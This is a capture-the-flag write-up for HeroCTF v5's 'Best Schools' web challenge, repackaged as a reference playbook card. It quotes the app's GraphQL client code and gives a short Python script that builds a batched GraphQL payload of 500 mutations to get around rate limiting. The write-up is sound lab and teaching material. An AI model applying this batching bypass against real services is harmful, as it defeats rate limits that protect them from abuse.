---
id: challenge-best-schools-d06808
name: Best Schools
description: 177 solves / 50 points Difficulty: Easy Overall difficulty for me (From 1-10 stars): ★☆☆☆☆☆☆☆☆☆
category: web
triggers: [best schools, general, heroctf v 5, best, schools]
tools: [python]
artifacts: [.json]
requires: [target]
auto: false
trusted: false
priority: 30
network: true
validation: imported
source_playbook: siunam321-ctf-writeups-14793f40afad
source_type: challenge
version: 1.0.0
level: technique
depends_on: [web-category-overview]
references: [skill:web-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# Best Schools

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `siunam321-ctf-writeups-14793f40afad.json` (`TECH-A50910FA1C20E844`)
**Source validation:** `imported`

## When to use

- Best Schools
- general
- HeroCTF V 5

## Steps

### 1. Enumeration

Home page: In here, we can add 1 to the number of clicks in each school, and get the flag. We can try to click the "Get The Flag!" button: When we clicked that, it returns "'Flag CyberSecurity School' is not the best, no flag for you". With that said, our goal should be getting more than 1337 number of clicks in "Flag CyberSecurity School". Now, if we proxy through our requests, we can see the following GraphQL queries: View source page: When we click the "Get The Flag!" button, it'll send a GET

```bash
function updateNbClick(schoolName)
{
    var updated_school = [];
    fetch("/graphql", {
        method: "POST",
        headers:{
                "Content-Type": "application/json",
                "Accept": "application/json"
            },
            body: JSON.stringify({query: `mutation { increaseClickSchool(schoolName: "${schoolName}"){schoolId, nbClick} }`})
    }).then(r => r.json())
    .then(
        function(data)
        {
            if(data.error != undefined)
            {
                alert(data.error)
            }
            document.getElementById(`click${data.data.increaseClickSchool.schoolId}`).innerHTML = data.data.increaseClickSchool.nbClick
        }
    )
}
```

**Expected:** [...] Welcome on the school ranking app ! It's very simple, just click on "i'm at this school" and the ranking will be updated ! [...] [...] function getFlag() { fetch("/flag", { method: "GET", headers:{ "Content-Type": "application/json", "Accept": "application/json" } }).then(r => r.json()) .then( function(data) { alert(data.data) } ) } [...] ... var schoolNames = ["Cyber Super School","University Of Cybersecurity","Flag CyberSecurity School","The Best Best CyberSecurity School"] function upda

### 2. Exploitation

That being said, it has implemented rate limiting. Hmm that's weird!! Can we bypass that?? Yes we can, and it's an attack in GraphQL: *GraphQL Batching Attack* In Paulo A. Silva blog, we could send multiple queries: Let's try that! Oh!! it works!! Now, let's copy those mutation query more than 1337 times, and we should able to get the flag! Generating payload Python script: We're very close! Nice! Let's get the flag! Flag: <REDACTED_FLAG>

```python
#!/usr/bin/env python3

if __name__ == '__main__':
    batchingPayload = '''{"query":"mutation { increaseClickSchool(schoolName: \\"Flag CyberSecurity School\\"){schoolId, nbClick} }"},'''
    lastBatchingPayload = '''{"query":"mutation { increaseClickSchool(schoolName: \\"Flag CyberSecurity School\\"){schoolId, nbClick} }"}'''
    print(f'[{batchingPayload * 499}{lastBatchingPayload}]')
```

## Placeholders to review

`POST`

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
